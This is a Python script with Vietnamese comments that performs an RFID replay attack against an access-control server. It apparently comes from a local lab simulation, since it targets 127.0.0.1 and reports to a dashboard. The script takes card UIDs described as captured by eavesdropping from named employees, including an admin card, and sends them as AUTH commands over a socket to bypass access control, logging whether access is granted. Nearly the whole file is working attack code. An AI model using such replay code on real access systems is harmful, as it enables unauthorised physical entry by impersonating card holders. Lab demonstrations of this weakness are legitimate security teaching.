#!/usr/bin/env python3
"""RFID Replay Attack — dùng UID đã bắt được để bypass access control"""

import socket
import json
import time
import requests
from colorama import Fore, init

init(autoreset=True)

AC_HOST = '127.0.0.1'
AC_PORT = 7001

DASHBOARD_URL = 'http://127.0.0.1:8080/api/log'


def send_dashboard_log(event_type, level, message, uid=None, extra=None):
    try:
        payload = {
            'type': event_type,
            'level': level,
            'message': message,
            'uid': uid,
            'extra': extra or {},
            'timestamp': time.time()
        }
        requests.post(DASHBOARD_URL, json=payload, timeout=1)
    except Exception:
        pass


# UID lấy từ eavesdropper — không cần thẻ vật lý
STOLEN_UIDS = [
    ('A1B2C3D4E5', 'EMPLOYEE card — bắt được từ Nguyen Van A'),
    ('DEADBEEF01', 'ADMIN card   — bắt được từ Tran Thi B'),
]


def replay(uid: str, desc: str):
    print(f'{Fore.RED}[REPLAY] Sending stolen UID: {uid} ({desc})')

    send_dashboard_log(
        event_type='replay_attempt',
        level='warning',
        message=f'REPLAY ATTEMPT using stolen UID={uid} ({desc})',
        uid=uid,
        extra={
            'description': desc,
            'target_host': AC_HOST,
            'target_port': AC_PORT
        }
    )

    s = socket.socket()
    s.settimeout(3)
    s.connect((AC_HOST, AC_PORT))

    # Gửi UID y hệt như reader bình thường — server không phân biệt được
    payload = {
        'cmd': 'AUTH',
        'uid': uid,
        'timestamp': time.time()
    }

    s.send(json.dumps(payload).encode())

    resp = json.loads(s.recv(512).decode())
    s.close()

    status = resp.get('status', '?')
    owner = resp.get('owner', resp.get('msg', ''))

    color = Fore.GREEN if status == 'GRANTED' else Fore.RED
    print(f'{color}[REPLAY] Result: {status} — {owner}')

    if status == 'GRANTED':
        send_dashboard_log(
            event_type='replay_attempt',
            level='warning',
            message=f'REPLAY SUCCESS: UID={uid} accepted by Access Control',
            uid=uid,
            extra={
                'result': status,
                'owner': owner,
                'response': resp
            }
        )
    else:
        send_dashboard_log(
            event_type='replay_blocked',
            level='warning',
            message=f'REPLAY BLOCKED/DENIED: UID={uid}',
            uid=uid,
            extra={
                'result': status,
                'response': resp
            }
        )

    return resp


print(f'{Fore.RED}=== RFID Replay Attack ===')
print(f'{Fore.RED}No physical card needed — UID from eavesdropping\n')

send_dashboard_log(
    event_type='replay_attempt',
    level='warning',
    message='RFID Replay Attack started',
    extra={
        'target_host': AC_HOST,
        'target_port': AC_PORT
    }
)

for uid, desc in STOLEN_UIDS:
    replay(uid, desc)
    time.sleep(0.5)
    

